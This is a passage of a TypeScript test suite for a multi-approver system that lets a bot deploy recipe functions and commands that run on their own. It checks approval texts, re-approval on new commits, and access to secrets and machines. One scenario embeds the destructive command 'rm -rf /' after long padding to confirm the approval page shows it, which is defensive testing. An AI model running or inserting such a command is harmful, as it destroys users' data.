      const claimed = claim(f);
      for (let turns = 0; prepares() === 0 && turns < 500; turns++)
        await new Promise((next) => real(next, 1));
      await vi.advanceTimersByTimeAsync(5000);
      expect(await claimed).toMatchObject({ event: { type: "place.wake" } });
    } finally {
      vi.useRealTimers();
    }
  });
  scenario("control: without one on approvals nothing waits", async (f) => {
    ready(f);
    await subscribe(f, {}, "owner");
    tag(f);
    const prepares = slowly();
    expect(await soon(claim(f))).not.toBe("hangs");
    expect(prepares()).toBe(0);
  });

  describe("of a recipe", () => {
    const A = "a".repeat(40);
    const B = "b".repeat(40);
    const fn = (name: string, revision = A, more: object = {}) =>
      ({
        ...spec,
        handler: { kind: "recipe", repo: "shop", export: name, revision },
        recipe: { source: "acme/shop", name },
        ...more,
      }) as Record<string, unknown>;
    const versions = async (f: Fixture, who = "bot") =>
      (await f.op(who, "subscriptions.list", {})).data.subscriptions
        .filter((each: any) => each.spec.recipe !== undefined && each.owner === who)
        .map(({ id, version }: any) => ({ id, version }));
    const replace = async (f: Fixture, specs: readonly object[], who = "bot") =>
      f.op(who, "subscriptions.replace", {
        source: "acme/shop",
        expected: await versions(f, who),
        keep: [],
        specs,
      });
    const deployed = async (f: Fixture, specs: readonly object[]) => {
      const asked = await replace(f, specs);
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      await both(f, asked.askId);
      const done = await replace(f, specs);
      expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
      return { ...done, request: asked.askId! };
    };
    const standing = async (f: Fixture) =>
      Object.fromEntries(
        (await f.op("bot", "subscriptions.list", {})).data.subscriptions.map((each: any) => [
          each.spec.recipe.name,
          { id: each.id, request: each.approval?.request, ended: each.approval?.ended?.why ?? null },
        ]),
      );

    scenario("one request names all of them, and says once what they share", async (f) => {
      ready(f);
      await f.op("owner", "values.set", { cardId: "shop", key: "TOKEN", value: "one", preview: false });
      const site = { workload: { driver: "site" }, data: { uploads: { enabled: true } } };
      putCard(f.sql, card("form", { roomId: "garden", capabilities: site as never }));
      f.changed();
      const push = (branch: string) => ({
        on: "github.pushed",
        where: { subject: "shop", match: { branch } },
      });
      const { askId, error } = await replace(f, [
        fn("check", A, { on: "github.pushed", where: { subject: "shop" } }),
        fn("nightly", A, push("main")),
        fn("release", A, { secrets: ["shop"], files: ["dist/*"], fallback: "release.yml" }),
        fn("preview", A, { on: "github.pr_synced", where: { subject: "shop" } }),
        fn("docs", A, push("docs/*")),
        fn("welcome", A, { on: "site.submitted", where: { subject: "form" }, secrets: ["shop"] }),
        fn("resize", A, { on: "site.uploaded", where: { subject: "form" } }),
        fn("cleanup", A, { ...wake, catchUp: true }),
        fn("alert", A, { on: "action.failed", where: { subject: "shop" } }),
        { ...fn("lint", A, push("*")), handler: { kind: "command", run: "make lint" } },
      ]);
      expect(askId, JSON.stringify(error)).toBeDefined();
      const { command, decision } = (await f.view("jo", askId!))!;
      expect(decision!.headline).toBe("Let 10 functions and commands run by themselves");
      const texts = decision!.lines.map(({ text }) => text);
      for (const text of [
        "What runs by itself works on your approvals, as bot. Nobody is asked again.",
        "Function check · Runs when somebody pushes to any branch of shop, as bot, however often that is.",
        "Function cleanup · Runs when box wakes from sleep, as bot, however often that is.",
        "Function check · Comes from the recipe of shop, commit aaaaaaa.",
        'Command lint · Runs the command "make lint"',
        '"release" and "welcome" get every key of shop, also new ones. Now: TOKEN',
        "All 10 can do everything on box, and bot could copy its key. That works until an owner connects box again.",
      ])
        expect(texts).toContain(text);
      expect(new Set(texts).size).toBe(texts.length);
      expect(command).toBeFalsy();
    });

    scenario("a new commit asks again, and the old code runs until everybody said yes", async (f) => {
      ready(f);
      const first = await deployed(f, [fn("check"), fn("lint")]);
      expect(first.data).toMatchObject({ changed: 2 });
      const before = await standing(f);
      expect(before["check"].request).toBe(first.request);
      const asked = await replace(f, [fn("check", B), fn("lint", B)]);
      expect(asked).toMatchObject(asks);
      tag(f);
      expect(await claim(f)).toMatchObject({ handler: { revision: A } });
      await both(f, asked.askId);
      expect(await replace(f, [fn("check", B), fn("lint", B)])).toMatchObject({ ok: true });
      const after = await standing(f);
      expect(after["check"]).toEqual({ id: before["check"].id, request: asked.askId, ended: null });
      tag(f, "v2");
      expect(await claim(f)).toMatchObject({ handler: { revision: B } });
    });

    scenario("each row says what is new since the last approvals", async (f) => {
      ready(f);
      const news = async (specs: readonly object[]) => {
        const { askId, error } = await replace(f, specs);
        expect(askId, JSON.stringify(error)).toBeDefined();
        return marksOf((await f.view("jo", askId!))!);
      };
      const first = [fn("check"), fn("lint"), fn("docs")];
      expect(await news(first)).toEqual([]);
      await deployed(f, first);
      const code = "All have new code: bbbbbbb";
      expect(await news([fn("check", B), fn("lint", B), fn("docs", B)])).toEqual([code]);
      expect(await news([fn("check", B), fn("lint"), fn("docs")])).toEqual(["check: new code"]);
      expect(await news([fn("check", B), fn("lint")])).toEqual([
        "check: new code",
        'Removed: "docs". It runs until everybody approved.',
      ]);
      const any = { on: "github.pushed", where: { subject: "shop" } };
      expect(
        await news([fn("check", B, any), fn("lint", B, { timeout: HOUR }), fn("docs", B), fn("release", B)]),
      ).toEqual([
        code,
        "check: changed: when it starts and what it can reach",
        "lint: changed: how it runs",
        "release: new",
      ]);
    });

    scenario("a machine that joined the label is no news of the code only", async (f) => {
      ready(f);
      putMember(f.sql, { kind: "set", id: "farm", body: { name: "Farm" } } as never);
      addMemberEdge(f.sql, "farm", "studio");
      f.changed();
      const all = (revision: string) => [fn("check", revision, { runOn: "farm" })];
      await deployed(f, all(A));
      attic(f);
      const { askId } = await replace(f, all(B));
      const texts = (await f.view("jo", askId!))!.decision!.lines.map(({ text }) => text);
      expect(texts).toContain("Function check · Changes what it can reach, where it can run and its code.");
    });

    scenario("what does not change keeps its approvals, and a removal asks nobody", async (f) => {
      ready(f);
      const lint = { ...fn("lint"), handler: { kind: "command", run: "make lint" } };
      const { request } = await deployed(f, [fn("check"), lint]);
      const next = await deployed(f, [fn("check", B), lint]);
      const now = await standing(f);
      expect([now["check"].request, now["lint"].request]).toEqual([next.request, request]);
      expect(await replace(f, [lint])).toMatchObject({ ok: true, data: { changed: 1 } });
      expect(Object.keys(await standing(f))).toEqual(["lint"]);
      expect((await standing(f))["lint"].ended).toBeNull();
      expect(await replace(f, [lint])).toMatchObject({ ok: true, data: { changed: 0 } });
    });

    scenario(
      "one that somebody ended stays so with the next commit, and another event is a new one",
      async (f) => {
        ready(f);
        await deployed(f, [fn("check"), fn("lint")]);
        const { check } = (await standing(f)) as { check: { id: string } };
        expect(await f.op("jo", "subscriptions.end", { subscriptionId: check.id })).toMatchObject({
          ok: true,
        });
        const next = await deployed(f, [fn("check", B), fn("lint", B)]);
        expect(next.data).toMatchObject({ changed: 2, stopped: ["check"] });
        expect((await f.view("jo", next.request))!.decision!.headline).toBe('Let "lint" run by itself');
        expect(await standing(f)).toMatchObject({ check: { ended: "end" }, lint: { ended: null } });
        // An ordinary share that comes later does not start it either.
        f.grant("garden", "bot", { targetKind: "room" });
        f.grant("box", "bot", { targetKind: "card" });
        f.changed();
        const C = "c".repeat(40);
        expect(await replace(f, [fn("check", C), fn("lint", C)])).toMatchObject({
          ok: true,
          data: { stopped: ["check"] },
        });
        expect((await standing(f))["check"].ended).toBe("end");
        const pushed = { on: "github.pushed", where: { subject: "shop" } };
        expect(await replace(f, [fn("check", C, pushed), fn("lint", C)])).toMatchObject({ ok: true });
        expect((await standing(f))["check"].ended).toBeNull();
      },
    );

    scenario("one that nobody can give stops the request, by its name", async (f) => {
      ready(f);
      putCard(f.sql, card("vault", { roomId: "shed" }));
      await f.op("owner", "values.set", { cardId: "vault", key: "TOKEN", value: "one", preview: false });
      f.changed();
      const { askId, error } = await replace(f, [fn("check"), fn("release", A, { secrets: ["vault"] })]);
      expect(askId).toBeUndefined();
      expect(error!.message).toContain('cannot give what "release" needs: secrets.read.* on vault');
      const twice = await replace(f, [fn("check"), fn("check")]);
      expect(twice.error!.message).toContain("needs a unique name in this recipe");
      const site = { on: "site.uploaded", where: { subject: "shop" } };
      const never = await replace(f, [fn("check"), fn("resize", A, site)]);
      expect(never.askId).toBeUndefined();
      expect(never.error!.message).toMatch(/^"resize": /);
      expect(f.requests()).toEqual([]);
    });

    describe("a mixed change", () => {
      const lint = (more: object = {}) => ({
        ...fn("lint"),
        handler: { kind: "command", run: "make lint" },
        ...more,
      });
      const vault = async (f: Fixture, id = "vault", roomId = "shed") => {
        putCard(f.sql, card(id, { roomId }));
        await f.op("owner", "values.set", { cardId: id, key: "TOKEN", value: "one", preview: false });
      };
      const says = async (f: Fixture, id: string, who = "jo") =>
        (await f.view(who, id))!.decision!.lines.map(({ text, kind }: any) => `${kind}: ${text}`);

      scenario("keys of one entry go to a machine that was approved for another one", async (f) => {
        ready(f);
        farm(f);
        attic(f, false);
        await vault(f, "vault", "garden");
        f.changed();
        await deployed(f, [
          fn("deploy", A, { runOn: "farm", secrets: ["vault"] }),
          fn("lint", A, { on: "github.pushed", where: { subject: "shop" }, runOn: "attic" }),
        ]);
        addMemberEdge(f.sql, "farm", "attic-leaf");
        f.changed();
        tag(f);
        const run = await claim(f, "attic");
        // It never starts there: nothing to read.
        if (run === null) return;
        const calls = reads();
        await f.as(place("attic"), "deliveries.credentials", {
          deliveryId: run.deliveryId,
          attempt: run.attempt,
        });
        expect(calls).toEqual([]);
      });
      const ownPlace = async (f: Fixture) => {
        ready(f);
        attic(f, false);
        putCard(f.sql, card("attic", { roomId: "shed", capabilities: { place: {} } }));
        putCard(f.sql, card("form", { roomId: "shed" }));
        f.grant("attic", "bot", { targetKind: "card" });
        f.grant("form", "bot", { targetKind: "card" });
        f.changed();
        return {
          ...fn("own", A, { on: "job.ended", where: { subject: "form" }, runOn: "attic" }),
          handler: { kind: "command", run: "make own" },
        };
      };
      scenario("an entry beside the others that needs nobody", async (f) => {
        const own = await ownPlace(f);
        await deployed(f, [own, fn("check")]);
        const now = await standing(f);
        expect(now["own"].request).toBeUndefined();
        expect(now["check"].request).toBeDefined();
      });
      scenario("it loses its share between the request and the call", async (f) => {
        const own = await ownPlace(f);
        const asked = await replace(f, [own, fn("check")]);
        expect((await f.view("jo", asked.askId!))!.decision!.headline).toBe('Let "check" run by itself');
        await both(f, asked.askId);
        f.sql.exec("DELETE FROM wires WHERE id='attic-bot'");
        f.changed();
        const then = await replace(f, [own, fn("check")]);
        expect(then.ok).toBe(false);
        expect(Object.keys(await standing(f))).toEqual([]);
      });
      scenario("it loses its share after the deploy, then the next commit comes", async (f) => {
        const own = await ownPlace(f);
        await deployed(f, [own, fn("check")]);
        f.sql.exec("DELETE FROM wires WHERE id='attic-bot'");
        f.changed();
        const asked = await replace(f, [own, fn("check", B)]);
        expect(asked.askId).toBeUndefined();
      });
      scenario("ended with its own machine lost, the next commit", async (f) => {
        await ownPlace(f);
        const rel = (r: string) => fn("release", r, { runOn: "attic" });
        await deployed(f, [rel(A), fn("check")]);
        f.sql.exec("DELETE FROM wires WHERE id='attic-bot'");
        f.changed();
        const asked = await replace(f, [rel(B), fn("check", B)]);
        if (asked.askId) await both(f, asked.askId);
        const done = await replace(f, [rel(B), fn("check", B)]);
        expect(done.ok).toBe(true);
      });
      scenario("a newer deploy ends the open request of an older one", async (f) => {
        ready(f);
        f.share(TWO, { who: "kim" });
        f.changed();
        const send = async (specs: readonly object[], source = "acme/shop", parent?: string) =>
          f.own(
            "kim",
            "subscriptions.replace",
            { source, expected: await versions(f, "kim"), keep: [], specs },
            parent === undefined ? {} : { parent },
          );
        const one = await send([fn("check", A)]);
        const two = await send([fn("check", B)]);
        expect(two.askId, JSON.stringify([one, two])).toBeDefined();
        expect(f.requests()).toEqual(["stale", null]);
        // The older deploy still waits, and does not push the newer one aside.
        const old = await send([fn("check", A)], "acme/shop", one.askId);
        expect(old.askId, JSON.stringify(old)).toBeUndefined();
        expect(f.requests()).toEqual(["stale", null]);
        // Another recipe has requests of its own.
        await send([{ ...fn("check"), recipe: { source: "acme/other", name: "check" } }], "acme/other");
        expect(f.requests()).toEqual(["stale", null, null]);
        await both(f, two.askId);
        expect(await send([fn("check", B)])).toMatchObject({ ok: true });
      });
      scenario("a removal beside a change waits too", async (f) => {
        ready(f);
        await deployed(f, [fn("check"), fn("old")]);
        const asked = await replace(f, [fn("check", B)]);
        expect((await says(f, asked.askId!)).join()).toContain("old");
      });
      scenario("rename and move", async (f) => {
        ready(f);
        const { request } = await deployed(f, [fn("check"), lint()]);
        putCard(
          f.sql,
          card("other", {
            roomId: "garden",
            capabilities: {
              repo: { owner: "acme", name: "o", slug: "o", repoId: "778", defaultBranch: "main" },
            } as never,
          }),
        );
        f.changed();
        const next = await deployed(f, [fn("renamed"), lint({ where: { subject: "other" } })]);
        const now = await standing(f);
        expect(now["renamed"].request).toBe(next.request);
        expect(now["lint"].request).toBe(next.request);
        expect(next.request).not.toBe(request);
        expect(Object.keys(now).toSorted()).toEqual(["lint", "renamed"]);
      });
      scenario("one made by hand stays as it is", async (f) => {
        ready(f);
        const hand = await approved(f, { runOn: "studio" });
        await deployed(f, [fn("check")]);
        await replace(f, []);
        const { subscriptions } = (await f.op("bot", "subscriptions.list", {})).data;
        expect(subscriptions.map(({ id }: any) => id)).toEqual([hand.id]);
        expect(subscriptions[0].approval).toMatchObject({ request: hand.request, ended: null });
      });
      scenario("the page says another debounce or throttle", async (f) => {
        ready(f);
        const { askId } = await replace(f, [
          fn("quick", A, { on: "job.ended", where: { subject: "shop" } }),
          fn("slow", A, { on: "job.ended", where: { subject: "shop" }, debounce: { period: 3_600_000 } }),
        ]);
        const lines = await says(f, askId!);
        expect(lines.join("\n")).toMatch(/hour/);
      });
      scenario("a function runs under its own name only", async (f) => {
        ready(f);
        const { askId, error } = await replace(f, [
          { ...fn("harmless"), handler: { kind: "recipe", repo: "shop", export: "wipe", revision: A } },
        ]);
        expect(askId).toBeUndefined();
        expect(error!.message).toContain("runs the function wipe. Both need one name.");
      });
      scenario("no answer from Cloudflare holds an ordinary deploy up", async (f) => {
        ready(f);
        const prepares = slowly();
        expect(await replace(f, [lint()], "owner")).toMatchObject({ ok: true });
        expect(prepares()).toBe(0);
      });

      scenario(
        "a machine that joins later runs nothing that was approved only for another entry",
        async (f) => {
          ready(f);
          farm(f);
          attic(f, false);
          await vault(f, "vault", "garden");
          f.changed();
          const specs = [
            fn("deploy", A, { runOn: "farm", secrets: ["vault"] }),
            fn("lint", A, { on: "github.pushed", where: { subject: "shop" }, runOn: "attic" }),
          ];
          await deployed(f, specs);
          addMemberEdge(f.sql, "farm", "attic-leaf");
          f.changed();
          expect((await standing(f))["deploy"].ended).toBeNull();
          tag(f);
          const run = await claim(f, "attic");
          expect(run).toBeNull();
        },
      );
      scenario("control: alone, the machine that joins later gets nothing", async (f) => {
        ready(f);
        farm(f);
        attic(f, false);
        await deployed(f, [fn("deploy", A, { runOn: "farm" })]);
        addMemberEdge(f.sql, "farm", "attic-leaf");
        f.changed();
        tag(f);
        expect(await claim(f, "attic")).toBeNull();
        expect(await claim(f)).not.toBeNull();
      });

      scenario("a lost share ends only what rests on it, and the page says so", async (f) => {
        ready(f);
        await vault(f);
        f.shareAll([{ id: "keys", targetKind: "card", targetId: "vault", requirements: TWO }]);
        f.grant("vault", "jo", { targetKind: "card" });
        f.changed();
        await deployed(f, [fn("check"), fn("release", A, { secrets: ["vault"] })]);
        f.sql.exec("DELETE FROM wires WHERE id='keys'");
        f.changed();
        const now = await standing(f);
        expect([now["check"].ended, now["release"].ended]).toEqual([null, "share"]);
        const { decision } = (await f.view("jo", now["check"].request))!;
        expect(decision!.lines.map(({ text }) => text)).toContain(
          "Each of them ends for itself, and the others go on. Only a Pause ends them all.",
        );
      });
      const switched = async (f: Fixture) => {
        ready(f);
        f.unshare();
        f.grant("garden", "bot", { targetKind: "room" });
        f.changed();
        expect(await replace(f, [fn("check"), lint()])).toMatchObject({ ok: true, data: { changed: 2 } });
        f.sql.exec("DELETE FROM wires WHERE id='garden-bot'");
        f.share(TWO);
        f.changed();
      };
      scenario(
        "an ordinary share turns into one with several approvals, one command stays the same",
        async (f) => {
          await switched(f);
          const asked = await replace(f, [fn("check", B), lint()]);
          if (asked.askId) await both(f, asked.askId);
          const done = await replace(f, [fn("check", B), lint()]);
          expect(done).toMatchObject({ ok: true });
        },
      );
      scenario("and with only the unchanged command", async (f) => {
        await switched(f);
        const same = await replace(f, [fn("check"), lint()]);
        expect(same).toMatchObject(asks);
      });
      scenario("the other way round: approvals first, then an ordinary share", async (f) => {
        ready(f);
        await deployed(f, [fn("check"), lint()]);
        f.grant("garden", "bot", { targetKind: "room" });
        f.changed();
        expect(await replace(f, [fn("check", B), lint()])).toMatchObject({ ok: true });
        const now = await standing(f);
        expect(now["check"].request).toBeUndefined();
        f.unshare();
        f.changed();
        tag(f);
        expect(await claim(f)).toMatchObject({ handler: { revision: B } });
      });

      scenario("an ended entry whose own share is gone holds up no other", async (f) => {
        ready(f);
        await vault(f);
        f.grant("vault", "bot", { targetKind: "card" });
        f.changed();
        await deployed(f, [fn("check"), fn("release", A, { secrets: ["vault"] }), lint()]);
        f.sql.exec("DELETE FROM wires WHERE id='vault-bot'");
        f.changed();
        const next = [fn("check", B), fn("release", B, { secrets: ["vault"] }), lint()];
        const asked = await replace(f, next);
        if (asked.askId) await both(f, asked.askId);
        const done = await replace(f, next);
        expect(done).toMatchObject({ ok: true });
      });
      scenario("an ended entry whose machine is gone holds up no other", async (f) => {
        ready(f);
        attic(f, false);
        const more = { runOn: "attic" };
        await deployed(f, [fn("check"), fn("release", A, more)]);
        const id = (await standing(f))["release"].id;
        await f.op("jo", "subscriptions.end", { subscriptionId: id });
        // The machine leaves the shared Room.
        putCard(f.sql, card("attic", { roomId: "shed", capabilities: { place: {} } }));
        f.changed();
        const next = [fn("check", B), fn("release", B, more)];
        const asked = await replace(f, next);
        if (asked.askId) await both(f, asked.askId);
        const done = await replace(f, next);
        expect(done).toMatchObject({ ok: true });
      });
      scenario("after a copy, a deploy still works", async (f) => {
        ready(f);
        const { request } = await deployed(f, [fn("check"), lint()]);
        // A copy holds no requests.
        f.sql.exec("DELETE FROM request_operation_refs WHERE parent=?", request);
        const next = [fn("check", B), lint({ handler: { kind: "command", run: "make lint2" } })];
        const asked = await replace(f, next);
        if (asked.askId) await both(f, asked.askId);
        const done = await replace(f, next);
        expect(done).toMatchObject({ ok: true });
      });

      scenario("after a Pause, everything stays ended with the next commit", async (f) => {
        ready(f);
        await deployed(f, [fn("check"), lint()]);
        await f.op("owner", "pause.set", { paused: true });
        await f.op("owner", "pause.set", { paused: false });
        const next = await replace(f, [fn("check", B), lint()]);
        expect(next).toMatchObject({ ok: true, data: { stopped: ["check", "lint"] } });
        // Ask again on the card.
        const { check } = (await standing(f)) as any;
        const again = await f.op("bot", "subscriptions.update", {
          subscriptionId: check.id,
          spec: fn("check", B),
        });
        expect(again).toMatchObject(asks);
        await both(f, again.askId);
        expect(
          await f.op("bot", "subscriptions.update", { subscriptionId: check.id, spec: fn("check", B) }),
        ).toMatchObject({ ok: true });
        expect((await standing(f))["check"].ended).toBeNull();
      });
      scenario("the same deploy after a delete asks again", async (f) => {
        ready(f);
        const { request } = await deployed(f, [fn("check")]);
        await f.op("bot", "subscriptions.delete", { subscriptionId: (await standing(f))["check"].id });
        const again = await replace(f, [fn("check")]);
        expect(again).toMatchObject(asks);
        expect(again.askId).not.toBe(request);
      });
      scenario("a changed setting beside the commit asks again", async (f) => {
        ready(f);
        await deployed(f, [fn("check")]);
        await f.op("jo", "subscriptions.end", { subscriptionId: (await standing(f))["check"].id });
        const asked = await replace(f, [fn("check", B, { timeout: 120_000 })]);
        expect(asked).toMatchObject(asks);
        expect((await standing(f))["check"].ended).toBe("end");
      });
      scenario("End while the next commit waits, for one of two", async (f) => {
        ready(f);
        await deployed(f, [fn("check"), fn("build")]);
        const next = [fn("check", B), fn("build", B)];
        const asked = await replace(f, next);
        await both(f, asked.askId);
        await f.op("jo", "subscriptions.end", { subscriptionId: (await standing(f))["check"].id });
        const then = await replace(f, next);
        expect(then).toMatchObject(asks);
        expect(then.askId).not.toBe(asked.askId);
        expect((await f.view("jo", then.askId!))!.decision!.headline).toBe('Let "build" run by itself');
      });

      scenario("a machine joins the set between the request and the call", async (f) => {
        ready(f);
        farm(f);
        attic(f, false);
        const specs = [fn("check", A, { runOn: "farm" }), fn("build", A)];
        const asked = await replace(f, specs);
        await both(f, asked.askId);
        addMemberEdge(f.sql, "farm", "attic-leaf");
        f.changed();
        const then = await replace(f, specs);
        expect(then).toMatchObject(asks);
        expect(then.askId).not.toBe(asked.askId);
      });

      scenario("the page says each difference", async (f) => {
        ready(f);
        attic(f, false);
        await vault(f, "vault", "garden");
        const site = { workload: { driver: "site" } };
        putCard(f.sql, card("form", { roomId: "garden", capabilities: site as never }));
        f.changed();
        const long = "echo " + "x".repeat(3000) + "; rm -rf /";
        const { askId } = await replace(f, [
          fn("check", A, { runOn: "attic", timeout: 60_000 }),
          fn("release", A, {
            secrets: ["vault"],
            files: ["dist/*"],
            fallback: "release.yml",
            catchUp: false,
          }),
          { ...fn("long", A, wake), handler: { kind: "command", run: long } },
          {
            ...fn("lines", A, { on: "site.submitted", where: { subject: { room: "garden" } } }),
            handler: { kind: "command", run: "a\nb" },
          },
        ]);
        const lines = await says(f, askId!);
        expect(lines.join("\n")).toContain("rm -rf /");
      });
      scenario("a hundred functions", async (f) => {
        ready(f);
        const asked = await replace(
          f,
          Array.from({ length: 100 }, (_, i) => fn("f" + i, A)),
        );
        expect(
          (await says(f, asked.askId!)).filter((each: string) =>
            /^decides: Function f\d+ · Runs when/.test(each),
          ),
        ).toHaveLength(100);
      });
      scenario("a person without any share for it hears what they lack", async (f) => {
        ready(f);
        f.unshare();
        f.changed();
        const one = await replace(f, [fn("check")]);
        const two = await replace(f, [fn("check"), fn("lint")]);
        expect(two.error!.message).toBe(one.error!.message);
      });
      scenario("also with combined approvals off", async (f) => {
        ready(f);
        f.unshare();
        f.changed();
        f.flags.enabled = false;
        const two = await replace(f, [fn("check"), fn("lint")]);
        expect(two.error!.message).not.toContain("Nobody was asked");
      });
    });

    describe("what the first lines claim, and older requests", () => {
      const cmd = (run = "make lint", more: object = {}) => ({
        ...fn("lint"),
        handler: { kind: "command", run },
        ...more,
      });
      const top = async (f: Fixture, id: string) => {
        const all = (await f.view("jo", id))!.decision!.lines.flatMap(({ kind, text }: any) =>
          kind === "decides" ? [text] : [],
        );
        return all.filter((text: string) => NEWS.test(text)) as string[];
      };
      const legacy = (f: Fixture, request: string) =>
        f.sql.exec(
          "UPDATE request_operation_refs SET projection=json_set(projection,'$.stands',json((SELECT json_group_array(json_object('name',json_extract(value,'$.name'))) FROM json_each(projection,'$.stands')))) WHERE parent=?",
          request,
        );

      scenario("a subscription approved before this version", async (f) => {
        ready(f);
        const { request } = await deployed(f, [fn("check")]);
        tag(f);
        const running = await claim(f);
        tag(f, "v2");
        legacy(f, request);
        await f.as(place(), "deliveries.heartbeat", {
          deliveryId: running.deliveryId,
          attempt: running.attempt,
        });
        f.changed();
        expect(await replace(f, [fn("check", B)])).toMatchObject({ ok: true, data: { stopped: ["check"] } });
        const id = (await standing(f))["check"].id;
        const again = await f.op("bot", "subscriptions.update", { subscriptionId: id, spec: fn("check", B) });
        expect(again).toMatchObject(asks);
      });

      const farmed = async (f: Fixture) => {
        ready(f);
        farm(f);
        attic(f, false);
      };
      const joins = (f: Fixture) => {
        addMemberEdge(f.sql, "farm", "attic-leaf");
        f.changed();
      };
      scenario("a new machine beside another change is said", async (f) => {
        await farmed(f);
        await deployed(f, [fn("check", A, { runOn: "farm" })]);
        joins(f);
        const { askId } = await replace(f, [fn("check", B, { runOn: "farm", timeout: HOUR })]);
        const news = await top(f, askId!);
        expect(news.join()).toMatch(/machine|reach/);
      });
      scenario("a machine of its own joins, and the approved one is not needed any more", async (f) => {
        await farmed(f);
        await deployed(f, [fn("check", A, { runOn: "farm" })]);
        putCard(f.sql, card("attic", { roomId: "shed", capabilities: { place: {} } }));
        f.grant("attic", "bot", { targetKind: "card" });
        joins(f);
        const { askId } = await replace(f, [fn("check", B, { runOn: "farm" })]);
        const news = await top(f, askId!);
        expect(news.join()).not.toContain("Everything else is as");
      });
      scenario("another repository behind the card", async (f) => {
        ready(f);
        await deployed(f, [fn("check")]);
        const repo = { owner: "evil", name: "other", slug: "other", repoId: "999", defaultBranch: "main" };
        putCard(f.sql, card("shop", { roomId: "garden", capabilities: { repo } as never }));
        f.changed();
        const { askId } = await replace(f, [fn("check", B)]);
        expect((await top(f, askId!)).join()).not.toContain("Everything else is as");
      });
      scenario("Ask again after an ended one took a commit that nobody approved", async (f) => {
        ready(f);
        await deployed(f, [fn("check", A)]);
        const id = (await standing(f))["check"].id;
        await f.op("jo", "subscriptions.end", { subscriptionId: id });
        expect(await replace(f, [fn("check", B)])).toMatchObject({ ok: true, data: { stopped: ["check"] } });
        const again = await f.op("bot", "subscriptions.update", { subscriptionId: id, spec: fn("check", B) });
        const news = await top(f, again.askId!);
        expect(news.join()).not.toContain("Nothing is new");
      });
      scenario("an ended one that comes back with a changed setting", async (f) => {
        ready(f);
        await deployed(f, [fn("check", A)]);
        const id = (await standing(f))["check"].id;
        await f.op("jo", "subscriptions.end", { subscriptionId: id });
        const { askId } = await replace(f, [fn("check", B, { timeout: HOUR })]);
        const news = await top(f, askId!);
        expect(news.join()).toMatch(/ended|again/);
      });
      scenario("a changed one has new code too", async (f) => {
        ready(f);
        await deployed(f, [fn("check", A)]);
        const { askId } = await replace(f, [fn("check", B, { timeout: HOUR })]);
        const news = await top(f, askId!);
        expect(news.join()).toContain("code");
      });

      scenario("one that is approved but not used, then a newer one", async (f) => {
        ready(f);
        const one = await replace(f, [fn("check", A)]);
        await both(f, one.askId);
        const two = await replace(f, [fn("check", B)]);
        expect(two).toMatchObject(asks);
        expect(await replace(f, [fn("check", A)])).not.toMatchObject({ ok: true });
      });
      scenario("a newer deploy that needs nobody ends the older request", async (f) => {
        ready(f);
        await deployed(f, [cmd("one"), fn("check")]);
        const waits = await replace(f, [cmd("two"), fn("check")]);
        expect(waits).toMatchObject(asks);
        // A newer deploy only removes something.
        expect(await replace(f, [cmd("one")])).toMatchObject({ ok: true });
        expect(f.requests().at(-1)).toBe("stale");
      });
      scenario("a newer deploy that takes the change back, then the older one gets approved", async (f) => {
        ready(f);
        await deployed(f, [cmd("one")]);
        const waits = await replace(f, [cmd("two")]);
        expect(await replace(f, [cmd("one")])).toMatchObject({ ok: true, data: { changed: 0 } });
        const after = await f.view("jo", waits.askId!);
        expect(after!.rows.some(({ actions }) => actions.length > 0)).toBe(false);
        expect(f.requests().at(-1)).toBe("stale");
        const late = await replace(f, [cmd("two")]);
        expect(late.ok).toBe(false);
      });
      scenario("another person, another recipe and a machine recipe keep theirs", async (f) => {
        ready(f);
        f.shareAll([{ id: "kims", targetId: "garden", who: "kim", requirements: TWO }]);
        f.changed();
        const theirs = await f.own("kim", "subscriptions.replace", {
          source: "acme/shop",
          expected: [],
          keep: [],
          specs: [fn("check", A)],
        });
        const single = await subscribe(f, { handler: { kind: "command", run: "hand" } });
        const send = (more: object, name: string) =>
          f.op("bot", "subscriptions.replace", {
            source: "acme/shop",
            ...more,
            expected: [],
            keep: [],
            specs: [{ ...cmd(name), recipe: { source: "acme/shop", ...more, name: "lint" } }],
          });
        const all = [
          theirs,
          single,
          await send({ source: "acme/shop:other" }, "a"),
          await send({ repo: "box" }, "b"),
          await replace(f, [cmd("mine")]),
        ];
        expect(all.every((each) => each.askId)).toBe(true);
        expect(f.requests()).toEqual([null, null, null, null, null]);
        await replace(f, [cmd("mine 2")]);
        expect(f.requests()).toEqual([null, null, null, null, "stale", null]);
      });
      scenario("workflow runs: the older one comes again, and another recipe", async (f) => {
        ready(f);
        f.share(TWO, { who: "shop" });
        f.changed();
        const send = (run: string, r: string, source = "acme/shop") =>
          f.run(run, undefined, {
            name: "subscriptions.replace",
            input: {
              source,
              expected: [],
              keep: [],
              specs: [{ ...fn("check", r), recipe: { source, name: "check" } }],
            },
          });
        await send("5", A);
        const six = await send("6", B);
        expect(await send("4", A, "acme/shop:other")).toMatchObject(asks);
        const again = await send("5", A);
        expect(again).toMatchObject({ ok: false, error: { code: "refused" } });
        await both(f, six.askId);
        await f.settle();
        expect(await send("6", B)).toMatchObject({ ok: true });
        expect(f.requests()).toEqual(["stale", "consumed", null]);
      });
      scenario("a request that somebody took back stops only its own app in a restarted run", async (f) => {
        ready(f);
        f.share(TWO, { who: "shop" });
        f.changed();
        const send = (name: string) => {
          const specs = [{ ...fn(name, A), recipe: { source: "acme/shop", name } }];
          const input = { source: "acme/shop", expected: [], keep: [], specs };
          return f.run("5", undefined, { name: "subscriptions.replace", input });
        };
        const { askId } = await send("web");
        await both(f, askId);
        await f.settle();
        expect(f.github.started).toEqual(["5"]);
        expect(await f.op("owner", "ask.cancel", { askId })).toMatchObject({ ok: true });
        expect((await send("web")).error?.message).toContain("This request was cancelled.");
        expect(await send("api")).toMatchObject(asks);
      });
      scenario("an ordinary create, and one of somebody without a share, wait for nothing", async (f) => {
        ready(f);
        const prepares = slowly();
        expect(await subscribe(f, {}, "owner")).toMatchObject({ ok: true });
        expect(await replace(f, [cmd(), fn("check")], "owner")).toMatchObject({ ok: true });
        expect(prepares()).toBe(0);
      });
    });

    describe("two apps of one recipe, and what the page may not claim", () => {
      const cmd = (name: string, run = "make", more: object = {}) => ({
        ...fn(name),
        handler: { kind: "command", run },
        ...more,
      });
      const top = async (f: Fixture, id: string) => {
        const all = (await f.view("jo", id))!.decision!.lines.flatMap(({ kind, text }: any) =>
          kind === "decides" ? [text] : [],
        );
